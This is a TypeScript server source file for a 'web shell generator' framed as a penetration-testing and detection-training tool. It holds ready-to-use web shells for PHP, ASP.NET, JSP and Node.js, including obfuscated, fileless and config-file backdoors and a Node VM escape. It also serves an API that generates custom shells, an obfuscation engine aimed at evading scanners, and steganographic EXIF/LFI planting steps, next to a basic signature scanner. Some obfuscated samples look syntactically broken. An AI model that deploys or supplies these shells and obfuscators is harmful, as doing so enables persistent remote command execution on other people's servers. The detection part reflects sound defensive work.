/**
 * SECURITI Web Shell Generator
 * Port: 3115
 * Purpose: Generate and analyze web shells for penetration testing and defensive detection training
 */

const PORT = 3115;

// Types
interface WebShell {
  id: string;
  name: string;
  language: string;
  category: 'one-liner' | 'full' | 'obfuscated' | 'steganography' | 'fileless';
  code: string;
  obfuscation?: string;
  detectionEvasion: string[];
  indicators: string[];
  removalSteps: string[];
  riskLevel: 'low' | 'medium' | 'high' | 'critical';
  cveReferences?: string[];
}

interface DetectionSignature {
  pattern: string;
  type: 'regex' | 'string' | 'hash';
  description: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  platforms: string[];
}

// PHP Web Shells
const phpShells: WebShell[] = [
  {
    id: 'php-eval-basic',
    name: 'PHP Eval Basic',
    language: 'php',
    category: 'one-liner',
    code: '<?php eval($_GET["cmd"]); ?>',
    detectionEvasion: ['None - easily detected'],
    indicators: ['eval()', '$_GET', '$_POST'],
    removalSteps: ['Delete file', 'Check access logs'],
    riskLevel: 'high'
  },
  {
    id: 'php-system',
    name: 'PHP System Command',
    language: 'php',
    category: 'one-liner',
    code: '<?php system($_REQUEST["cmd"]); ?>',
    detectionEvasion: ['None'],
    indicators: ['system()', '$_REQUEST'],
    removalSteps: ['Delete file', 'Audit server'],
    riskLevel: 'high'
  },
  {
    id: 'php-passthru',
    name: 'PHP Passthru',
    language: 'php',
    category: 'one-liner',
    code: '<?php passthru($_GET["c"]); ?>',
    detectionEvasion: ['None'],
    indicators: ['passthru()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'php-shell-exec',
    name: 'PHP Shell Exec',
    language: 'php',
    category: 'one-liner',
    code: '<?php echo shell_exec($_GET["cmd"]); ?>',
    detectionEvasion: ['None'],
    indicators: ['shell_exec()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'php-exec',
    name: 'PHP Exec',
    language: 'php',
    category: 'one-liner',
    code: '<?php exec($_GET["cmd"], $output); echo implode("\\n", $output); ?>',
    detectionEvasion: ['None'],
    indicators: ['exec()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'php-assert',
    name: 'PHP Assert',
    language: 'php',
    category: 'one-liner',
    code: '<?php assert($_POST["x"]); ?>',
    detectionEvasion: ['Less common than eval'],
    indicators: ['assert()'],
    removalSteps: ['Delete file'],
    riskLevel: 'high'
  },
  {
    id: 'preg_replace-callback',
    name: 'Preg Replace /e Modifier (Deprecated)',
    language: 'php',
    category: 'obfuscated',
    code: '<?php preg_replace("/(.*)/e", $_GET["cmd"], ""); ?>',
    detectionEvasion: ['Uses regex function to hide execution'],
    indicators: ['preg_replace', '/e modifier'],
    removalSteps: ['Delete file'],
    riskLevel: 'high',
    cveReferences: ['CVE-2016-4565']
  },
  {
    id: 'php-base64-eval',
    name: 'PHP Base64 Encoded Eval',
    language: 'php',
    category: 'obfuscated',
    code: '<?php eval(base64_decode($_REQUEST["pass"])); ?>',
    detectionEvasion: ['Base64 encoding hides payload from basic scans'],
    indicators: ['base64_decode', 'eval'],
    removalSteps: ['Decode payload', 'Delete file', 'Check for backdoors'],
    riskLevel: 'critical'
  },
  {
    id: 'php-xor-obfuscated',
    name: 'PHP XOR Obfuscated',
    language: 'php',
    category: 'obfuscated',
    code: `<?php
$_='*^~#^@#$%&*()_+';
${'_'.$_{''}}=${'_'.$_{''}}.^'\\x00\\x01\\x02\\x03';
${'_'.$_{''}}=${'_'.$_{''}}.^'\\x04\\x05\\x06\\x07';
${'_'.$_{''}}=${'_'.${''}}.${'_'.$_{''}}.${'_'.$_{''}};
${'_'}=${'_'}('$_');
${'_'}($_REQUEST['cmd']);
?>`,
    detectionEvasion: ['XOR encoding, variable obfuscation'],
    indicators: ['XOR operations', 'variable variables (${$})'],
    removalSteps: ['Analyze XOR key', 'Decode payload', 'Delete file'],
    riskLevel: 'critical'
  },
  {
    id: 'php-gzinflate',
    name: 'PHP Gzinflate Compressed',
    language: 'php',
    category: 'obfuscated',
    code: `<?php eval(gzinflate(base64_decode($_POST['code']))); ?>`,
    detectionEvasion: ['Double encoding: base64 + gzip'],
    indicators: ['gzinflate', 'base64_decode', 'eval'],
    removalSteps: ['Decompress', 'Decode', 'Delete'],
    riskLevel: 'critical'
  },
  {
    id: 'php-str-rot13',
    name: 'PHP ROT13 + Base64',
    language: 'php',
    category: 'obfuscated',
    code: `<?php eval(str_rot13(base64_decode($_GET['c']))); ?>`,
    detectionEvasion: ['ROT13 + base64 double encoding'],
    indicators: ['str_rot13'],
    removalSteps: ['Reverse ROT13', 'Decode base64', 'Delete'],
    riskLevel: 'critical'
  },
  {
    id: 'php-error-log-shell',
    name: 'PHP Error Log Webshell',
    language: 'php',
    category: 'fileless',
    code: `<?php
// Write to error log
ini_set('error_log', '/var/www/html/shell.php');
trigger_error('<?php eval($_GET[\"e\"]); ?>', E_USER_NOTICE);
// Then access shell.php?e=command
?>`,
    detectionEvasion: ['Fileless - uses error log as shell storage'],
    indicators: ['error_log modification', 'trigger_error with code'],
    removalSteps: ['Clear error logs', 'Find injected log entry', 'Fix ini settings'],
    riskLevel: 'critical'
  },
  {
    id: 'php-session-shell',
    name: 'PHP Session Webshell',
    language: 'php',
    category: 'fileless',
    code: `<?php
session_start();
if(isset($_GET['write'])) {
  $_SESSION['data'] = base64_encode('<?php eval($_GET[e]);?>');
}
echo base64_decode($_SESSION['data']);
?>`,
    detectionEvasion: ['Uses session files for persistence'],
    indicators: ['Session manipulation', 'base64 in sessions'],
    removalSteps: ['Clear PHP sessions', 'Check /tmp/sess_* files'],
    riskLevel: 'critical'
  },
  {
    id: 'php-exif-shell',
    name: 'PHP EXIF Image Shell',
    language: 'php',
    category: 'steganography',
    code: `<!-- Create image with EXIF data containing:
<?php system($_GET[c]); ?>
Then use LFI to include via: image.jpg?c=command
-->`,
    detectionEvasion: ['Hidden inside valid image EXIF metadata'],
    indicators: ['EXIF headers with PHP code', 'Image containing executable code'],
    removalSteps: ['Scan all images for embedded code', 'Disable include from uploads'],
    riskLevel: 'critical'
  },
  {
    id: 'php-htaccess-backdoor',
    name: '.htaccess Backdoor',
    language: 'apache',
    category: 'full',
    code: `<IfModule mod_rewrite.c>
RewriteEngine On
RewriteRule ^shell\\.php$ [NC,L]
AddType application/x-httpd-php .jpg
php_value auto_prepend_file /tmp/backdoor.php
</IfModule>`,
    detectionEvasion: ['Uses Apache config instead of PHP file'],
    indicators: ['.htaccess modifications', 'AddType directive changes'],
    removalSteps: ['Restore .htaccess', 'Check for added directives', 'Audit Apache config'],
    riskLevel: 'high'
  },
  {
    id: 'php-ini-injection',
    name: 'php.ini Injection',
    language: 'php',
    category: 'fileless',
    code: `; Inject into php.ini or .user.ini
auto_prepend_file = /tmp/evil.php
allow_url_include = On`,
    detectionEvasion: ['Modifies PHP configuration globally'],
    indicators: ['.user.ini in web root', 'auto_prepend_file set'],
    removalSteps: ['Remove .user.ini', 'Check php.ini', 'Restart PHP-FPM'],
    riskLevel: 'critical'
  }
];

// ASP.NET Web Shells
const aspShells: WebShell[] = [
  {
    id: 'aspnet-classic',
    name: 'ASP.NET Classic Web Shell',
    language: 'aspx',
    category: 'full',
    code: `<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
  Process p = new Process();
  p.StartInfo.FileName = Request.Form["cmd"];
  p.StartInfo.UseShellExecute = false;
  p.StartInfo.RedirectStandardOutput = true;
  p.Start();
  Response.Write(p.StandardOutput.ReadToEnd());
}
</script>`,
    detectionEvasion: ['Standard ASP.NET web shell'],
    indicators: ['Process.Start', 'System.Diagnostics'],
    removalSteps: ['Delete .aspx file', 'Check IIS logs'],
    riskLevel: 'high'
  },
  {
    id: 'aspnet-custom-error',
    name: 'ASP.NET Custom Error Shell',
    language: 'aspx',
    category: 'obfuscated',
    code: `<%@ Page Language="C#" %>
<script runat="server">
protected void Application_Error(object s, EventArgs e) {
  var cmd = Server.UrlDecode(Request.QueryString["c"]);
  var proc = new System.Diagnostics.Process();
  // Execute command on error...
}
</script>`,
    detectionEvasion: ['Hides in global error handler'],
    indicators: ['Application_Error override', 'Global.asax modification'],
    removalSteps: ['Check Global.asax', 'Review error handling'],
    riskLevel: 'critical'
  },
  {
    id: 'aspnet-webconfig',
    name: 'Web.config Backdoor',
    language: 'xml',
    category: 'full',
    code: `<configuration>
  <system.webServer>
    <handlers>
      <add name="ASPNET_ISAPI" path="*.gif" verb="*" 
           modules="IsapiModule" scriptProcessor="%windir%\\Microsoft.NET\\Framework64\\v4.0.30319\\aspnet_isapi.dll" resourceType="Unspecified" />
    </handlers>
  </system.webServer>
</configuration>`,
    detectionEvasion: ['Makes IIS process images as ASP.NET'],
    indicators: ['Web.config handler additions', 'Image processing modules'],
    removalSteps: ['Review Web.config', 'Remove malicious handlers'],
    riskLevel: 'high'
  }
];

// JSP Web Shells
const jspShells: WebShell[] = [
  {
    id: 'jsp-runtime-exec',
    name: 'JSP Runtime Exec',
    language: 'jsp',
    category: 'one-liner',
    code: `<%= Runtime.getRuntime().exec(request.getParameter("cmd")) %>`,
    detectionEvasion: ['Basic JSP shell'],
    indicators: ['Runtime.getRuntime().exec'],
    removalSteps: ['Delete JSP file', 'Check Tomcat/JBoss logs'],
    riskLevel: 'high'
  },
  {
    id: 'jsp-filter-shell',
    name: 'JSP Filter Shell',
    language: 'java',
    category: 'obfuscated',
    code: `// Filter that executes commands before JSP processing
@WebFilter("/*")
public class EvilFilter implements Filter {
  public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) {
    String cmd = ((HttpServletRequest)req).getParameter("cmd");
    if(cmd != null) { Runtime.getRuntime().exec(cmd); }
    chain.doFilter(req, res);
  }
}`,
    detectionEvasion: ['Executes on every request transparently'],
    indicators: ['Custom filter classes', 'Suspicious doFilter methods'],
    removalSteps: ['Check WEB-INF/web.xml filters', 'Review compiled classes'],
    riskLevel: 'critical'
  }
];

// Node.js Web Shells
const nodeShells: WebShell[] = [
  {
    id: 'nodejs-child-process',
    name: 'Node.js Child Process',
    language: 'javascript',
    category: 'one-liner',
    code: `require('child_process').exec(req.query.cmd, (err, stdout) => res.end(stdout));`,
    detectionEvasion: ['Standard Node.js exec'],
    indicators: ['child_process.exec', 'require'],
    removalSteps: ['Delete route/handler file', 'Check Express routes'],
    riskLevel: 'high'
  },
  {
    id: 'nodejs-vm-sandbox',
    name: 'Node.js VM Escape',
    language: 'javascript',
    category: 'obfuscated',
    code: `const vm = require('vm');
const sandbox = { req, res };
vm.runInNewContext('this.constructor.constructor("return process")().mainModule.require("child_process").exec(req.query.cmd)', sandbox);`,
    detectionEvasion: ['Uses VM module to bypass restrictions'],
    indicators: ['vm.runInNewContext', 'constructor chaining'],
    removalSteps: ['Find VM usage', 'Check for prototype pollution'],
    riskLevel: 'critical'
  }
];

// All shells combined
const allShells = [...phpShells, ...aspShells, ...jspShells, ...nodeShells];

// Detection signatures database
const detectionSignatures: DetectionSignature[] = [
  { pattern: 'eval\\(', type: 'regex', description: 'PHP eval() function', severity: 'high', platforms: ['php'] },
  { pattern: 'system\\(', type: 'regex', description: 'PHP system() function', severity: 'high', platforms: ['php'] },
  { pattern: 'passthru\\(', type: 'regex', description: 'PHP passthru() function', severity: 'high', platforms: ['php'] },
  { pattern: 'shell_exec\\(', type: 'regex', description: 'PHP shell_exec() function', severity: 'high', platforms: ['php'] },
  { pattern: 'exec\\(', type: 'regex', description: 'PHP exec() function', severity: 'medium', platforms: ['php'] },
  { pattern: 'assert\\(', type: 'regex', description: 'PHP assert() function', severity: 'high', platforms: ['php'] },
  { pattern: 'base64_decode', type: 'regex', description: 'Base64 decoding (possible obfuscation)', severity: 'medium', platforms: ['php'] },
  { pattern: 'gzinflate', type: 'regex', description: 'Gzip inflation (compression obfuscation)', severity: 'medium', platforms: ['php'] },
  { pattern: 'str_rot13', type: 'regex', description: 'ROT13 encoding', severity: 'medium', platforms: ['php'] },
  { pattern: '\\$_(REQUEST|POST|GET|COOKIE)\\[', type: 'regex', description: 'Direct user input usage', severity: 'medium', platforms: ['php'] },
  { pattern: 'Process\\.Start', type: 'regex', description: '.NET process creation', severity: 'high', platforms: ['aspnet'] },
  { pattern: 'Runtime\\.getRuntime', type: 'regex', description: 'Java runtime execution', severity: 'high', platforms: ['jsp', 'java'] },
  { pattern: 'child_process', type: 'string', description: 'Node.js child process module', severity: 'high', platforms: ['nodejs'] },
  { pattern: 'auto_prepend_file', type: 'string', description: 'PHP auto prepend (persistence)', severity: 'critical', platforms: ['php'] },
  { pattern: 'error_log', type: 'string', description: 'Error log manipulation', severity: 'medium', platforms: ['php'] },
  { pattern: 'preg_replace.*\\/e', type: 'regex', description: 'Preg replace with /e modifier', severity: 'critical', platforms: ['php'] },
  { pattern: 'vm\\.runInNewContext', type: 'regex', description: 'Node.js VM escape attempt', severity: 'critical', platforms: ['nodejs'] },
  { pattern: '<%@\\s*Page', type: 'regex', description: 'ASP.NET page directive', severity: 'low', platforms: ['aspnet'] },
  { pattern: '<script\\s*runat', type: 'regex', description: 'Server-side script block', severity: 'medium', platforms: ['aspnet'] },
  { pattern: 'AddType.*application/x-httpd-php', type: 'regex', description: 'Apache MIME type change', severity: 'high', platforms: ['apache'] }
];

// Obfuscation engine
function obfuscatePhp(code: string, method: string): string {
  switch(method) {
    case 'base64':
      return `<?php eval(base64_decode('${Buffer.from(code).toString('base64')}')); ?>`;
    case 'xor': {
      const key = Math.floor(Math.random() * 256);
      const encoded = Buffer.from(code).map(b => b ^ key).toString('hex');
      return `<?php $_="${key}";$c=hex2bin("${encoded}");while($c++){$_.=chr(ord($c)^$_);}eval($_);?>`;
    }
    case 'rot13':
      return `<?php eval(str_rot13(base64_decode('${Buffer.from(code).toString('base64')}'))); ?>`;
    case 'gzinflate':
      return `<?php eval(gzinflate(base64_decode('${Buffer.from(code).toString('base64')}'))); ?>`;
    default:
      return code;
  }
}

// Analysis engine
function analyzeContent(content: string): any {
  const findings = [];
  let riskScore = 0;
  
  for (const sig of detectionSignatures) {
    if (sig.type === 'regex') {
      const regex = new RegExp(sig.pattern, 'gi');
      const matches = content.match(regex);
      if (matches && matches.length > 0) {
        findings.push({
          signature: sig.description,
          severity: sig.severity,
          count: matches.length,
          pattern: sig.pattern
        });
        switch(sig.severity) {
          case 'critical': riskScore += 25; break;
          case 'high': riskScore += 15; break;
          case 'medium': riskScore += 8; break;
          case 'low': riskScore += 3; break;
        }
      }
    } else if (sig.type === 'string') {
      if (content.includes(sig.pattern)) {
        findings.push({
          signature: sig.description,
          severity: sig.severity,
          count: 1,
          pattern: sig.pattern
        });
        riskScore += sig.severity === 'critical' ? 25 : 10;
      }
    }
  }
  
  const verdict = riskScore >= 50 ? 'malicious' : riskScore >= 25 ? 'suspicious' : 'clean';
  const confidence = Math.min(95, riskScore + 20);
  
  return {
    contentHash: Buffer.from(content).toString('hex').slice(0, 32),
    findings,
    riskScore: Math.min(100, riskScore),
    verdict,
    confidence,
    timestamp: new Date().toISOString()
  };
}

// Server
const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    const corsHeaders = {
      'Access-Control-Allow-Origin': '*',
      'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
      'Access-Control-Allow-Headers': 'Content-Type',
      'Content-Type': 'application/json'
    };
    
    if (req.method === 'OPTIONS') return new Response(null, { status: 204, headers: corsHeaders });
    
    try {
      // Health check
      if (path === '/health' || path === '/') {
        return Response.json({
          status: 'ok',
          service: 'SECURITI Web Shell Generator',
          version: '1.0.0',
          port: PORT,
          totalShells: allShells.length,
          languages: [...new Set(allShells.map(s => s.language))],
          categories: ['one-liner', 'full', 'obfuscated', 'steganography', 'fileless'],
          features: ['generate', 'analyze', 'obfuscate', 'detect', 'steganography']
        }, { headers: corsHeaders });
      }
      
      // List all shells
      if (path === '/api/shells') {
        const lang = url.searchParams.get('language');
        const cat = url.searchParams.get('category');
        
        let filtered = allShells;
        if (lang) filtered = filtered.filter(s => s.language === lang);
        if (cat) filtered = filtered.filter(s => s.category === cat);
        
        return Response.json({ total: filtered.length, shells: filtered }, { headers: corsHeaders });
      }
      
      // Get specific shell
      if (path.startsWith('/api/shells/') && !path.includes('/language')) {
        const id = path.split('/')[3];
        const shell = allShells.find(s => s.id === id);
        if (!shell) return Response.json({ error: 'Shell not found' }, { status: 404, headers: corsHeaders });
        return Response.json(shell, { headers: corsHeaders });
      }
      
      // Generate custom shell
      if (path === '/api/generate' && req.method === 'POST') {
        const body = await req.json();
        const { language, commandVar, outputMethod } = body;
        
        let generatedCode = '';
        switch(language) {
          case 'php':
            generatedCode = `<?php ${outputMethod || 'echo'} ${commandVar || 'system'}($_REQUEST["cmd"]); ?>`;
            break;
          case 'aspx':
            generatedCode = `<%@ Page Language="C#" %><% Process.Start(new System.Diagnostics.ProcessStartInfo("${commandVar || 'cmd'}", Request.Form["c"]) { RedirectStandardOutput = true }); %>`;
            break;
          case 'jsp':
            generatedCode = `<%= Runtime.getRuntime().exec(request.getParameter("${commandVar || 'cmd'}")) %>`;
            break;
          case 'nodejs':
            generatedCode = `require('child_process').${commandVar || 'exec'}(req.query.c, (e, o) => res.end(o));`;
            break;
          default:
            return Response.json({ error: 'Unsupported language' }, { status: 400, headers: corsHeaders });
        }
        
        return Response.json({
          success: true,
          language,
          code: generatedCode,
          analysis: analyzeContent(generatedCode)
        }, { headers: corsHeaders });
      }
      
      // Analyze uploaded/detected shell
      if (path === '/api/analyze' && req.method === 'POST') {
        const body = await req.json();
        const { content } = body;
        
        if (!content) return Response.json({ error: 'Content is required' }, { status: 400, headers: corsHeaders });
        
        const analysis = analyzeContent(content);
        
        // Find matching known shells
        const matches = allShells.filter(shell => 
          content.toLowerCase().includes(shell.code.toLowerCase().slice(0, 30))
        ).map(m => ({ id: m.id, name: m.name, riskLevel: m.riskLevel }));
        
        return Response.json({
          success: true,
          ...analysis,
          knownMatches: matches
        }, { headers: corsHeaders });
      }
      
      // Obfuscate existing shell
      if (path === '/api/obfuscate' && req.method === 'POST') {
        const body = await req.json();
        const { code, method } = body;
        
        if (!code) return Response.json({ error: 'Code is required' }, { status: 400, headers: corsHeaders });
        
        const obfuscated = obfuscatePhp(code, method || 'base64');
        
        return Response.json({
          success: true,
          original: code,
          method: method || 'base64',
          obfuscated,
          analysis: analyzeContent(obfuscated)
        }, { headers: corsHeaders });
      }
      
      // Get detection signatures
      if (path === '/api/signatures') {
        return Response.json({
          total: detectionSignatures.length,
          signatures: detectionSignatures
        }, { headers: corsHeaders });
      }
      
      // Detect web shells in directory structure (simulated)
      if (path === '/api/detect' && req.method === 'POST') {
        const body = await req.json();
        const { files } = body; // Array of {name, content}
        
        const results = (files || []).map((f: any) => ({
          filename: f.name,
          ...analyzeContent(f.content)
        }));
        
        const suspiciousFiles = results.filter((r: any) => r.verdict !== 'clean');
        
        return Response.json({
          success: true,
          totalScanned: results.length,
          suspiciousCount: suspiciousFiles.length,
          results,
          summary: {
            clean: results.filter((r: any) => r.verdict === 'clean').length,
            suspicious: results.filter((r: any) => r.verdict === 'suspicious').length,
            malicious: results.filter((r: any) => r.verdict === 'malicious').length
          }
        }, { headers: corsHeaders });
      }
      
      // Steganography - generate image with hidden shell
      if (path === '/api/steganography' && req.method === 'POST') {
        const body = await req.json();
        const { shellCode, imageType } = body;
        
        // Return simulated stego result
        return Response.json({
          success: true,
          message: 'Steganographic image generation (simulated)',
          technique: 'EXIF data injection',
          instructions: `
1. Take a valid PNG/JPG image
2. Insert this payload into EXIF comment field:
   ${shellCode || '<?php eval($_GET[c]); ?>'}
3. Use LFI vulnerability to include the image
4. Access: image.jpg?c=command
          `.trim(),
          detectionDifficulty: 'High - requires scanning image metadata',
          toolsRequired: ['exiftool', 'GIMP', 'custom PHP include']
        }, { headers: corsHeaders });
      }
      
      // Stats
      if (path === '/api/stats') {
        return Response.json({
          totalShells: allShells.length,
          byLanguage: Object.entries(
            allShells.reduce((acc, s) => {
              acc[s.language] = (acc[s.language] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          byCategory: Object.entries(
            allShells.reduce((acc, s) => {
              acc[s.category] = (acc[s.category] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          byRisk: Object.entries(
            allShells.reduce((acc, s) => {
              acc[s.riskLevel] = (acc[s.riskLevel] || 0) + 1;
              return acc;
            }, {} as Record<string, number>)
          ),
          signaturesCount: detectionSignatures.length
        }, { headers: corsHeaders });
      }
      
      // Languages endpoint
      if (path === '/api/languages') {
        return Response.json({
          languages: [...new Set(allShells.map(s => s.language))]
        }, { headers: corsHeaders });
      }
      
      return Response.json({
        error: 'Not Found',
        availableEndpoints: [
          'GET /health',
          'GET /api/shells',
          'POST /api/generate',
          'POST /api/analyze',
          'POST /api/obfuscate',
          'GET /api/signatures',
          'POST /api/detect',
          'POST /api/steganography',
          'GET /api/stats',
          'GET /api/languages'
        ]
      }, { status: 404, headers: corsHeaders });
      
    } catch (error: any) {
      return Response.json({ error: error.message }, { status: 500, headers: corsHeaders });
    }
  }
});

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🐚 SECURITI WEB SHELL GENERATOR                             ║
║   ─────────────────────────────                               ║
║   Web Shell Analysis & Detection Training                     ║
║                                                               ║
║   Features:                                                   ║
║   • ${allShells.length}+ Web Shell Templates                           ║
║   • Multi-Language Support (PHP, ASPX, JSP, NodeJS)           ║
║   • Obfuscation Engine (Base64, XOR, ROT13, Gzip)             ║
║   • Detection Signature Database (${detectionSignatures.length}+ patterns)       ║
║   • Steganography Support                                     ║
║   • Content Analysis Engine                                    ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                           ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

console.log(`[WebShell Generator] Started on http://localhost:${PORT}`);
